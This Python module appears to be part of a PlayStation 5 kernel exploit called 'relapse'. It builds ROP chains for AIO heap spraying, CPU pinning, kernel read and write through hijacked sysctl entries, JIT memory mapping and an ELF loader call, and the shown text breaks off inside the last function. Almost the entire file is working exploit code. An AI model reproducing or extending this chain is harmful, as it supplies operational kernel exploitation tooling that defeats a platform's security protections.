"""Relapse exploit ROP chain stages — mixin class with all stage_* builders.

Each stage builds a self-contained ROP chain that the PS5 executes, then
sends results back to the PC over the TCP back-channel.

This module is a mixin: RelapseStageMixin is inherited by RelapseOrchestrator
in relapse.py, which provides __init__, _new_rop, _reload_dest, etc.
"""
import struct
from rop import AIO_REQ_SIZE, AF_UNIX, SOCK_STREAM


class RelapseStageMixin:
    """All stage_* methods for the relapse exploit.

    Expects the host class to provide:
      self.N, self.LC, self.LK, self.kbase, self.ro
      self.SCRATCH, self.CONN_FD_LOC, self.RELOAD_SIZE
      self._new_rop(), self._reload_dest(), self.kaddr()
      self.diag (bool): when True, stages emit TCP checkpoint markers
    """

    diag = False

    def _diag_marker(self, r, tag8):
        """Emit an 8-byte TCP checkpoint if diag mode is on."""
        if self.diag:
            r.notif_tcp_later(tag8.ljust(8, b'_')[:8])

    # ── Helpers ──────────────────────────────────────────────────────

    def _place_string(self, r, s):
        if isinstance(s, str):
            s = s.encode()
        return r.place(s + b'\x00')

    def _place_u32(self, r, v):
        return r.place(struct.pack('<I', v))

    def _place_u64(self, r, v):
        return r.place_qw(v)

    def stage_relocate_workarea(self, size=0x20000):
        """Allocate private RW space and let the host select the next chain.

        This stage executes in the original CHAIN_B. Both the mmap result and
        the host-selected destination live in the stage's own chain data, so
        it never writes to the old SCRATCH or CHAIN_A pool addresses.
        """
        print(f'[relapse] Stage: relocate_workarea (size={size:#x})')
        r = self._new_rop()
        LK = r.fw.lk
        if self.diag:
            r.align()
            reloc_marker = r.notif_slot()
        self._diag_marker(r, b'S:RELOC ')

        # Same anonymous mmap flags used by stage_mmap_fd for RW staging.
        r.align()
        r.set_r8(0xFFFFFFFF)             # fd = -1
        r.pop_rdi(0)                      # addr = NULL
        r.pop_rdx(3)                      # PROT_READ | PROT_WRITE
        r.pop_rsi(size)
        r.pop_rcx(0x1002)                 # MAP_PRIVATE | MAP_ANON
        r.call_lk('mmap')
        result_store_slot = r.pos() + 8
        r.pop_rdi(0)
        r.store()
        self._diag_marker(r, b'R:MMAPOK')

        send_buf_slot = r.tcp_send(8)

        # Receive one 8-byte destination chosen by the host. The host can
        # select the old CHAIN_A when mmap fails, allowing normal cleanup.
        r.align()
        fd_copy_dst = r.pos() + 8
        r.pop_rdi(0)
        r.pop_rdx(8)
        r.pop_rsi(self.CONN_FD_LOC)
        r.call_n(r.fw.sn['plt_memcpy'])
        self._diag_marker(r, b'R:FDCPY ')

        r.align()
        r.set_r8(0)
        r.pop_rax(0x1D)                   # recvfrom
        selected_fd_slot = r.target()
        r.pop_rdi(0)
        r.pop_rdx(8)
        selected_buf_slot = r.pos() + 8
        r.pop_rsi(0)
        r.pop_rcx(0x40)                   # MSG_WAITALL
        r.qw(r.LK_base + LK['clean_syscall'])
        self._diag_marker(r, b'R:SELREC')
        r.set(fd_copy_dst, r.addr(selected_fd_slot))

        source_slots = r.reload_loop_selected(
            size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC,
            checkpoint_prefix=b'R:' if self.diag else None)

        # These slots follow the terminal reload sequence; they are data only.
        result_data = r.zeros(8)
        selected_data = r.zeros(8)
        r.set(result_store_slot, r.addr(result_data))
        r.set(send_buf_slot, r.addr(result_data))
        r.set(selected_buf_slot, r.addr(selected_data))
        for slot in source_slots:
            r.set(slot, r.addr(selected_data))
        if self.diag:
            r.set(reloc_marker, r.addr(r.place(b'RELAPSE RELOC\x00')))
        return r.build(auto_ending=False)

    def stage_copy_conn_fd(self, new_fd_loc):
        """Move the accepted TCP fd out of libSceNet's pool, then ACK it."""
        print(f'[relapse] Stage: copy_conn_fd (dest={new_fd_loc:#x})')
        r = self._new_rop()
        if self.diag:
            r.align()
            copy_marker = r.notif_slot()
        self._diag_marker(r, b'S:COPYF ')
        r.pop_rdi(new_fd_loc)
        r.pop_rdx(8)
        r.pop_rsi(self.CONN_FD_LOC)
        r.call_n(r.fw.sn['plt_memcpy'])

        send_buf_slot = r.tcp_send(8)
        r.set(send_buf_slot, new_fd_loc)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                      conn_fd_loc=self.CONN_FD_LOC)
        if self.diag:
            r.set(copy_marker, r.addr(r.place(b'RELAPSE COPYFD\x00')))
        return r.build(auto_ending=False)

    def _place_mib(self, r, mib):
        data = b''.join(struct.pack('<i', m) for m in mib)
        return r.place(data)

    def _emit_aio_read_on_fd(self, r, fd_addr, req_buf, sink_buf, id_out):
        LOAD = r._lc(r.fw.lc['load_rdi'])
        r.pop_rax(0); r.pop_rdi(req_buf); r.store()
        r.pop_rax(1); r.pop_rdi(req_buf + 0x08); r.store()
        r.pop_rax(sink_buf); r.pop_rdi(req_buf + 0x10); r.store()
        r.pop_rax(0); r.pop_rdi(req_buf + 0x18); r.store()
        r.pop_rdi(fd_addr)
        r.qw(LOAD)
        r.pop_rdi(req_buf + 0x20); r.store()
        r.align()
        r.pop_rdi(req_buf); r.pop_rdx(3)
        r.pop_rsi(1); r.pop_rcx(id_out)
        r.call_lk('aio_submit_read')

    def _emit_socketpair_aio(self, r, pair_addr, req_buf, sink_buf, id_out):
        LOAD = r._lc(r.fw.lc['load_rdi'])
        r.align()
        r.pop_rdi(AF_UNIX); r.pop_rdx(0)
        r.pop_rsi(SOCK_STREAM); r.pop_rcx(pair_addr)
        r.call_lk('socketpair')
        r.pop_rax(0)
        r.pop_rdi(req_buf + 0x00); r.store()
        r.pop_rax(1)
        r.pop_rdi(req_buf + 0x08); r.store()
        r.pop_rax(sink_buf)
        r.pop_rdi(req_buf + 0x10); r.store()
        r.pop_rax(0)
        r.pop_rdi(req_buf + 0x18); r.store()
        r.pop_rdi(pair_addr)
        r.qw(LOAD)
        r.pop_rdi(req_buf + 0x20); r.store()
        r.align()
        r.pop_rdi(req_buf); r.pop_rdx(3)
        r.pop_rsi(1); r.pop_rcx(id_out)
        r.call_lk('aio_submit_read')

    def _emit_cpuset_jop(self, r, syscall_nr, mask_addr):
        r.align()
        r.set_r8(mask_addr)
        r.pop_rax(syscall_nr)
        r.pop_rdi(3)
        r.pop_rdx(0xFFFFFFFFFFFFFFFF)
        r.pop_rsi(1)
        r.pop_rcx(0x10)
        r.qw(r._lk('clean_syscall'))

    # ── AIO cleanup ──────────────────────────────────────────────────

    def stage_aio_cleanup(self, ids_data, count):
        """Cancel + delete AIO requests and close their socketpair fds.
        ids_data: bytes with count uint32 AIO IDs.
        Returns 8B: [cancel_rv(4), delete_rv(4)]."""
        print(f'[relapse] Stage: aio_cleanup ({count} IDs)')
        r = self._new_rop()
        self._diag_marker(r, b'S:AIO_CL')
        S = self.SCRATCH
        ids_addr = S + 0x1200
        states_buf = S + 0x1400
        result = S + 0x1F00

        # Write IDs to SCRATCH
        for i in range(count):
            gid = struct.unpack_from('<I', ids_data, i * 4)[0]
            r.pop_rax(gid)
            r.pop_rdi(ids_addr + i * 4); r.store()

        # Cancel all (do NOT delete — the AIO spray memory overlaps with
        # sysctl OID nodes; freeing it corrupts the sysctl tree and crashes)
        r.align()
        r.pop_rdi(ids_addr); r.pop_rdx(states_buf); r.pop_rsi(count)
        r.call_lk('aio_multi_cancel')
        r.pop_rdi(result); r.store()
        r.pop_rax(0)
        r.pop_rdi(result + 4); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_close_fds(self, fds):
        """Close a list of file descriptors. Returns 4B: [count(4)]."""
        print(f'[relapse] Stage: close_fds ({len(fds)} fds)')
        r = self._new_rop()
        self._diag_marker(r, b'S:CLOSE_')
        S = self.SCRATCH
        result = S + 0x1F00

        for fd in fds:
            r.align()
            r.pop_rdi(fd)
            r.call_lk('close')

        r.pop_rax(len(fds))
        r.pop_rdi(result); r.store()
        buf_slot = r.tcp_send(4)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    # ── AIO setup stages ────────────────────────────────────────────

    def stage_get_affinity(self):
        print(f'[relapse] Stage: get_affinity')
        r = self._new_rop()
        self._diag_marker(r, b'S:GET_AF')
        S = self.SCRATCH
        mask_addr = S + 0x1E80
        result_addr = S + 0x1F20
        r.pop_rax(0)
        r.pop_rdi(mask_addr); r.store()
        r.pop_rdi(mask_addr + 8); r.store()
        self._emit_cpuset_jop(r, 0x1E7, mask_addr)
        r.pop_rdi(result_addr); r.store()
        rv_slot = r.tcp_send(4)
        r.set(rv_slot, result_addr)
        mk_slot = r.tcp_send(16)
        r.set(mk_slot, mask_addr)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_park_workers(self, batch_idx, n_per_batch=4):
        print(f'[relapse] Stage: park_workers #{batch_idx} ({n_per_batch})')
        r = self._new_rop()
        self._diag_marker(r, b'S:PARK_W')
        S = self.SCRATCH
        park_fd_addr = S + 0x700
        pair_buf = S + 0x710
        req_buf = S + 0x720
        sink_buf = S + 0x760
        park_ids = S + 0x780
        if batch_idx == 0:
            r.align()
            r.pop_rdi(AF_UNIX); r.pop_rdx(0)
            r.pop_rsi(SOCK_STREAM); r.pop_rcx(pair_buf)
            r.call_lk('socketpair')
            LOAD = r._lc(r.fw.lc['load_rdi'])
            r.pop_rdi(pair_buf)
            r.qw(LOAD)
            r.pop_rdi(park_fd_addr); r.store()
        for i in range(n_per_batch):
            self._emit_aio_read_on_fd(
                r, park_fd_addr, req_buf, sink_buf,
                park_ids + (batch_idx * n_per_batch + i) * 4)
        r.pop_rax(0x0BADC0DE + batch_idx)
        r.pop_rdi(S + 0x1F20); r.store()
        buf_slot = r.tcp_send(4)
        r.set(buf_slot, S + 0x1F20)
        # Return park socketpair fds (8 bytes, only valid for batch 0)
        buf_slot2 = r.tcp_send(8)
        r.set(buf_slot2, pair_buf)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    # ── Sysctl stages ───────────────────────────────────────────────

    def stage_name_to_mib(self, name):
        """Resolve sysctl name → numeric MIB via sysctl.name2oid.
        Returns 20B: [rv(4), mib[0](4), mib[1](4), mib[2](4), mib[3](4)]."""
        print(f'[relapse] Stage: name_to_mib ({name})')
        r = self._new_rop()
        self._diag_marker(r, b'S:NAME_T')
        S = self.SCRATCH
        mib_buf = S + 0x1E00
        lenp = S + 0x1E40
        name_mib = S + 0x1E50
        result = S + 0x1F00
        r.pop_rax(0); r.pop_rdi(name_mib); r.store()
        r.pop_rax(3); r.pop_rdi(name_mib + 4); r.store()
        r.pop_rax(0x60); r.pop_rdi(lenp); r.store()
        name_addr = S + 0x1E70
        name_bytes = name.encode()
        for i in range(0, len(name_bytes), 8):
            chunk = name_bytes[i:i+8].ljust(8, b'\x00')
            val = struct.unpack('<Q', chunk)[0]
            r.pop_rax(val); r.pop_rdi(name_addr + i); r.store()
        if len(name_bytes) % 8 == 0:
            r.pop_rax(0); r.pop_rdi(name_addr + len(name_bytes)); r.store()
        r.align()
        r.pop_rdi(name_mib); r.pop_rdx(mib_buf)
        r.pop_rsi(2); r.pop_rcx(lenp)
        r.call_lk('__sysctl')
        r.pop_rdi(result); r.store()
        # Send rv + mib data: copy mib_buf to result+4, then send 20 bytes
        r.align()
        r.pop_rdi(result + 4); r.pop_rdx(16); r.pop_rsi(mib_buf)
        r.call_n(r.fw.sn['plt_memcpy'])
        buf_slot = r.tcp_send(20)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_write_test(self, name, test_value=0x41414141):
        print(f'[relapse] Stage: write_test ({name}, 0x{test_value:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:WRITE_')
        S = self.SCRATCH
        out_buf = S + 0x1F00
        lenp = S + 0x1F10
        val_buf = S + 0x1F18
        r.pop_rax(0)
        r.pop_rdi(out_buf); r.store()
        r.pop_rdi(out_buf + 4); r.store()
        r.pop_rax(4)
        r.pop_rdi(lenp); r.store()
        r.align()
        na_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(lenp); r.pop_rsi(out_buf); r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rdi(out_buf + 8); r.store()
        r.pop_rax(test_value)
        r.pop_rdi(val_buf); r.store()
        r.align()
        r.set_r8(4)
        nw_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0); r.pop_rcx(val_buf)
        r.call_lk('sysctlbyname')
        r.pop_rax(4)
        r.pop_rdi(lenp); r.store()
        r.align()
        nr_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(lenp); r.pop_rsi(out_buf + 4); r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        buf_slot = r.tcp_send(12)
        r.set(buf_slot, out_buf)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        name_off = r.place(name.encode() + b'\x00')
        r.set(na_slot, r.addr(name_off))
        r.set(nw_slot, r.addr(name_off))
        r.set(nr_slot, r.addr(name_off))
        return r.build(auto_ending=False)

    def stage_pin_cpu(self, core=9):
        """Pin thread to a CPU core and set real-time priority.
        Matches wobkot's pin_to_core + set_rtprio."""
        print(f'[relapse] Stage: pin_cpu (core={core}, rtprio=REALTIME)')
        r = self._new_rop()
        self._diag_marker(r, b'S:PIN_C_')
        S = self.SCRATCH

        SYS_CPUSET_SETAFFINITY = 0x1E8
        CPU_LEVEL_WHICH = 3
        CPU_WHICH_TID = 1
        cpuset_buf = S + 0xA00
        r.pop_rax(1 << core)
        r.pop_rdi(cpuset_buf); r.store()
        r.pop_rax(0)
        r.pop_rdi(cpuset_buf + 8); r.store()
        r.align()
        r.pop_rax(SYS_CPUSET_SETAFFINITY)
        r.set_args(CPU_LEVEL_WHICH, CPU_WHICH_TID, 0xFFFFFFFFFFFFFFFF, 16)
        r.set_r8(cpuset_buf)
        r.qw(r._lk('clean_syscall'))

        SYS_RTPRIO_THREAD = 0x1D2
        RTP_SET = 1
        RTP_PRIO_REALTIME = 2
        rtprio_buf = S + 0xA20
        r.pop_rax((0x100 << 16) | RTP_PRIO_REALTIME)
        r.pop_rdi(rtprio_buf); r.store()
        r.align()
        r.pop_rax(SYS_RTPRIO_THREAD)
        r.set_args(RTP_SET, 0, rtprio_buf)
        r.qw(r._lk('clean_syscall'))

        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_unpin_cpu(self):
        """Restore normal scheduling: all cores, no rtprio."""
        print(f'[relapse] Stage: unpin_cpu')
        r = self._new_rop()
        self._diag_marker(r, b'S:UNPIN_')
        S = self.SCRATCH

        SYS_CPUSET_SETAFFINITY = 0x1E8
        CPU_LEVEL_WHICH = 3
        CPU_WHICH_TID = 1
        cpuset_buf = S + 0xA00
        r.pop_rax(0xFFFFFFFFFFFFFFFF)
        r.pop_rdi(cpuset_buf); r.store()
        r.pop_rdi(cpuset_buf + 8); r.store()
        r.align()
        r.pop_rax(SYS_CPUSET_SETAFFINITY)
        r.set_args(CPU_LEVEL_WHICH, CPU_WHICH_TID, 0xFFFFFFFFFFFFFFFF, 16)
        r.set_r8(cpuset_buf)
        r.qw(r._lk('clean_syscall'))

        SYS_RTPRIO_THREAD = 0x1D2
        RTP_SET = 1
        RTP_PRIO_NORMAL = 0
        rtprio_buf = S + 0xA20
        r.pop_rax(0)
        r.pop_rdi(rtprio_buf); r.store()
        r.align()
        r.pop_rax(SYS_RTPRIO_THREAD)
        r.set_args(RTP_SET, 0, rtprio_buf)
        r.qw(r._lk('clean_syscall'))

        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    # ── Kernel R/W stages ───────────────────────────────────────────

    def stage_kread_batch(self, addrs):
        """Read up to 16 kernel dwords via the sysctl window.
        All addresses must share the same high 32 bits."""
        print(f'[relapse] Stage: kread_batch ({len(addrs)} addrs)')
        r = self._new_rop()
        self._diag_marker(r, b'S:KREAD_')
        S = self.SCRATCH
        result_buf = S + 0x1E00
        lenp = S + 0x1F10
        name_a_slots = []
        name_b_slots = []
        val_slots = []
        for i, addr in enumerate(addrs):
            lo = addr & 0xFFFFFFFF
            out_off = result_buf + i * 8
            r.align()
            r.set_r8(4)
            na_slot = r.pos() + 8
            r.pop_rdi(0)
            r.pop_rdx(0); r.pop_rsi(0)
            va_slot = r.pos() + 8
            r.pop_rcx(0)
            r.call_lk('sysctlbyname')
            name_a_slots.append(na_slot)
            val_slots.append((va_slot, lo))
            r.pop_rax(4)
            r.pop_rdi(lenp); r.store()
            r.align()
            nb_slot = r.pos() + 8
            r.pop_rdi(0)
            r.pop_rdx(lenp); r.pop_rsi(out_off)
            r.pop_rcx(0)
            r.call_lk('sysctlbyname')
            name_b_slots.append(nb_slot)
        buf_slot = r.tcp_send(len(addrs) * 8)
        r.set(buf_slot, result_buf)
        r.sleep(5000)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        name_a_off = r.place(b'kern.smp.cpus\x00')
        name_b_off = r.place(b'kern.smp.maxcpus\x00')
        for s in name_a_slots:
            r.set(s, r.addr(name_a_off))
        for s in name_b_slots:
            r.set(s, r.addr(name_b_off))
        for va_slot, lo in val_slots:
            voff = r.place(struct.pack('<I', lo))
            r.set(va_slot, r.addr(voff))
        return r.build(auto_ending=False)

    def stage_kwrite32(self, addr, value):
        print(f'[relapse] Stage: kwrite32(0x{addr:x}, 0x{value:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:KWRITE')
        S = self.SCRATCH
        r.align()
        r.set_r8(4)
        na_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0)
        va_slot = r.pos() + 8
        r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.align()
        r.set_r8(4)
        nb_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0)
        vw_slot = r.pos() + 8
        r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rax(1)
        r.pop_rdi(S + 0x1F20); r.store()
        buf_slot = r.tcp_send(1)
        r.set(buf_slot, S + 0x1F20)
        r.sleep(5000)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        name_a_off = r.place(b'kern.smp.cpus\x00')
        name_b_off = r.place(b'kern.smp.maxcpus\x00')
        val_lo_off = r.place(struct.pack('<I', addr & 0xFFFFFFFF))
        val_wr_off = r.place(struct.pack('<I', value & 0xFFFFFFFF))
        r.set(na_slot, r.addr(name_a_off))
        r.set(nb_slot, r.addr(name_b_off))
        r.set(va_slot, r.addr(val_lo_off))
        r.set(vw_slot, r.addr(val_wr_off))
        return r.build(auto_ending=False)

    def stage_kwrite32_batch(self, writes):
        """Batch multiple kwrite32 operations into one chain.
        writes: list of (addr, value) tuples. All addrs must share
        the same high 32 bits. Max ~8 writes per chain.
        Returns 1B: [0x01]."""
        print(f'[relapse] Stage: kwrite32_batch ({len(writes)} writes)')
        r = self._new_rop()
        self._diag_marker(r, b'S:KWRITE')
        S = self.SCRATCH
        na_slots = []
        nb_slots = []
        va_slots = []
        vw_slots = []
        for _ in writes:
            r.align()
            r.set_r8(4)
            na_slot = r.pos() + 8
            r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0)
            va_slot = r.pos() + 8
            r.pop_rcx(0)
            r.call_lk('sysctlbyname')
            na_slots.append(na_slot)
            va_slots.append(va_slot)
            r.align()
            r.set_r8(4)
            nb_slot = r.pos() + 8
            r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0)
            vw_slot = r.pos() + 8
            r.pop_rcx(0)
            r.call_lk('sysctlbyname')
            nb_slots.append(nb_slot)
            vw_slots.append(vw_slot)
        r.pop_rax(1)
        r.pop_rdi(S + 0x1F20); r.store()
        buf_slot = r.tcp_send(1)
        r.set(buf_slot, S + 0x1F20)
        r.sleep(5000)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        name_a_off = r.place(b'kern.smp.cpus\x00')
        name_b_off = r.place(b'kern.smp.maxcpus\x00')
        for i, (addr, value) in enumerate(writes):
            val_lo_off = r.place(struct.pack('<I', addr & 0xFFFFFFFF))
            val_wr_off = r.place(struct.pack('<I', value & 0xFFFFFFFF))
            r.set(na_slots[i], r.addr(name_a_off))
            r.set(nb_slots[i], r.addr(name_b_off))
            r.set(va_slots[i], r.addr(val_lo_off))
            r.set(vw_slots[i], r.addr(val_wr_off))
        return r.build(auto_ending=False)

    def stage_kwrite32_oidc(self, value):
        """Write through OID C (p1003_1b.priority_scheduling) to change
        OID B's window high."""
        print(f'[relapse] Stage: kwrite32_oidc(0x{value:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:KWRITE')
        S = self.SCRATCH
        r.align()
        r.set_r8(4)
        nc_slot = r.pos() + 8
        r.pop_rdi(0); r.pop_rdx(0); r.pop_rsi(0)
        vc_slot = r.pos() + 8
        r.pop_rcx(0)
        r.call_lk('sysctlbyname')
        r.pop_rax(1)
        r.pop_rdi(S + 0x1F20); r.store()
        buf_slot = r.tcp_send(1)
        r.set(buf_slot, S + 0x1F20)
        r.sleep(5000)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        name_c_off = r.place(b'p1003_1b.priority_scheduling\x00')
        val_off = r.place(struct.pack('<I', value & 0xFFFFFFFF))
        r.set(nc_slot, r.addr(name_c_off))
        r.set(vc_slot, r.addr(val_off))
        return r.build(auto_ending=False)

    # ── Payload stages ──────────────────────────────────────────────

    def stage_jitshm_create(self, size):
        """Call jitshm_create(name="", size, PROT_RWX) — syscall 0x215.
        Returns 8B: [fd_or_err(8)]. Requires JIT-entitled authid."""
        print(f'[relapse] Stage: jitshm_create ({size} bytes)')
        r = self._new_rop()
        self._diag_marker(r, b'S:JITSHM')
        S = self.SCRATCH
        result = S + 0x1E00
        name_buf = S + 0x1D00

        r.pop_rax(0)
        r.pop_rdi(name_buf); r.store()

        # jitshm_create(name, size, prot) — syscall 0x215
        r.align()
        r.pop_rax(0x215)
        r.pop_rdi(name_buf)
        r.pop_rdx(7)
        r.pop_rsi(size)
        r.pop_rcx(0)
        r.qw(r._lk('clean_syscall'))
        r.pop_rdi(result); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_mmap_fd(self, size, fd, prot=7, flags=1):
        """mmap(0, size, prot, flags, fd, 0). Returns 8B: [addr(8)]."""
        print(f'[relapse] Stage: mmap_fd (size={size}, fd={fd})')
        r = self._new_rop()
        self._diag_marker(r, b'S:MMAP_F')
        S = self.SCRATCH
        result = S + 0x1E00

        r.align()
        r.set_r8(fd)
        r.pop_rdi(0)
        r.pop_rdx(prot)
        r.pop_rsi(size)
        r.pop_rcx(flags)
        r.call_lk('mmap')
        r.pop_rdi(result); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_recv_into(self, dest_addr, size):
        print(f'[relapse] Stage: recv_into(0x{dest_addr:x}, {size})')
        r = self._new_rop()
        self._diag_marker(r, b'S:RECV_I')
        S = self.SCRATCH
        CONN_FD = self.CONN_FD_LOC
        r.align()
        mcpy_dst = r.pos() + 8
        r.pop_rdi(0)
        r.pop_rdx(8)
        r.pop_rsi(CONN_FD)
        r.call_n(r.fw.sn['plt_memcpy'])
        r.align()
        r.set_r8(0)
        r.pop_rax(0x1D)
        recv_fd = r.target()
        r.pop_rdi(0)
        r.pop_rdx(size)
        r.pop_rsi(dest_addr)
        r.pop_rcx(0x40)
        r.qw(r._lk('clean_syscall'))
        r.pop_rdi(S + 0x1F20); r.store()
        r.set(mcpy_dst, r.addr(recv_fd))
        buf_slot = r.tcp_send(4)
        r.set(buf_slot, S + 0x1F20)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE, conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_socket_ipv6_pair(self):
        """Create two AF_INET6 SOCK_DGRAM sockets. Returns 8B: [fd0(4), fd1(4)]."""
        print(f'[relapse] Stage: socket_ipv6_pair')
        r = self._new_rop()
        self._diag_marker(r, b'S:SOCKET')
        S = self.SCRATCH
        result = S + 0x1F00

        r.align()
        r.pop_rdi(28)         # AF_INET6
        r.pop_rdx(0)          # SOCK_DGRAM
        r.pop_rsi(2)
        r.call_lk('socket')
        r.pop_rdi(result); r.store()

        r.align()
        r.pop_rdi(28)
        r.pop_rdx(0)
        r.pop_rsi(2)
        r.call_lk('socket')
        r.pop_rdi(result + 4); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_setsockopt_ipv6(self, fd0, fd1):
        """Set IPV6_2292PKTOPTIONS on fd0 and IPV6_PKTINFO on fd1.
        Returns 8B: [rv0(4), rv1(4)]."""
        print(f'[relapse] Stage: setsockopt_ipv6 (fd0={fd0}, fd1={fd1})')
        r = self._new_rop()
        self._diag_marker(r, b'S:SETSOC')
        S = self.SCRATCH
        result = S + 0x1F00
        cmsghdr_buf = S + 0x1D00  # 0x18 bytes
        pktinfo_buf = S + 0x1D20  # 0x14 bytes

        # Build cmsghdr: {len=0x14, level=IPPROTO_IPV6(41), type=IPV6_TCLASS(61)}
        r.pop_rax(0x14)
        r.pop_rdi(cmsghdr_buf); r.store()
        r.pop_rax(41)   # IPPROTO_IPV6
        r.pop_rdi(cmsghdr_buf + 4); r.store()
        r.pop_rax(61)   # IPV6_TCLASS
        r.pop_rdi(cmsghdr_buf + 8); r.store()
        r.pop_rax(0)
        r.pop_rdi(cmsghdr_buf + 12); r.store()
        r.pop_rdi(cmsghdr_buf + 16); r.store()
        r.pop_rdi(cmsghdr_buf + 20); r.store()

        # setsockopt(fd0, IPPROTO_IPV6, IPV6_2292PKTOPTIONS, cmsghdr, 0x18)
        r.align()
        r.set_r8(0x18)
        r.pop_rdi(fd0)
        r.pop_rdx(25)   # IPPROTO_IPV6
        r.pop_rsi(41)   # IPV6_2292PKTOPTIONS
        r.pop_rcx(cmsghdr_buf)
        r.call_lk('setsockopt')
        r.pop_rdi(result); r.store()

        # Zero pktinfo buf
        r.pop_rax(0)
        for i in range(0, 0x14, 8):
            r.pop_rdi(pktinfo_buf + i); r.store()

        # setsockopt(fd1, IPPROTO_IPV6, IPV6_PKTINFO, pktinfo, 0x14)
        r.align()
        r.set_r8(0x14)
        r.pop_rdi(fd1)
        r.pop_rdx(46)   # IPPROTO_IPV6
        r.pop_rsi(41)   # IPV6_PKTINFO
        r.pop_rcx(pktinfo_buf)
        r.call_lk('setsockopt')
        r.pop_rdi(result + 4); r.store()

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_create_single_pipe(self):
        """Create one blocking pipe pair. Returns 8B: [rd(4), wr(4)]."""
        print(f'[relapse] Stage: create_single_pipe')
        r = self._new_rop()
        self._diag_marker(r, b'S:CREATE')
        S = self.SCRATCH
        pipe_buf = S + 0x1D00
        result = S + 0x1F00

        r.align()
        r.pop_rdi(pipe_buf); r.pop_rsi(0)
        r.call_lk('pipe2')

        r.align()
        r.pop_rdi(result); r.pop_rdx(8); r.pop_rsi(pipe_buf)
        r.call_n(r.fw.sn['plt_memcpy'])

        buf_slot = r.tcp_send(8)
        r.set(buf_slot, result)
        r.reload_loop(self._reload_dest(), size=self.RELOAD_SIZE,
                       conn_fd_loc=self.CONN_FD_LOC)
        return r.build(auto_ending=False)

    def stage_call_elfldr(self, entry, rw0=0, rw1=0, rwpipe0=0, rwpipe1=0,
                           pipe_f_data=0, kernel_data_base=0, dlsym_addr=0):
        """Build elfldr_args and call entry via pivot. Returns 8B: [rv(4), pad(4)]."""
        print(f'[relapse] Stage: call_elfldr (entry=0x{entry:x})')
        r = self._new_rop()
        self._diag_marker(r, b'S:CALL_E')
        LC_POP_RDI = r.fw.lc['pop_rdi']
        LC_PIVOT = r.fw.lc['pivot']
        LC_STORE = r.fw.lc['store']
        S = self.SCRATCH
        result_addr = S + 0x1F00
        PIVOT_FWD = S + 0x1C00
        PIVOT_RET = S + 0x1C40
        NST = S + 0x1B00
        NST = (NST & ~0xF) | 8

        # elfldr_args_t layout:
        #   +0x00: syscall_wrapper (void*)   — getpid from libkernel
        #   +0x08: rwpipe (int*)             — pointer to [rd, wr] on stack
        #   +0x10: rwpair (int*)             — pointer to [fd0, fd1] on stack
        #   +0x18: pipe_f_data (uintptr_t)
        #   +0x20: kernel_data_base (uintptr_t)
        #   +0x28: payloadout (int*)         — pointer to result
        args_buf = S + 0x1D20
        rwpipe_buf = S + 0x1D80  # int[2]
        rwpair_buf = S + 0x1D90  # int[2]
        payloadout = S + 0x1DA0  # int

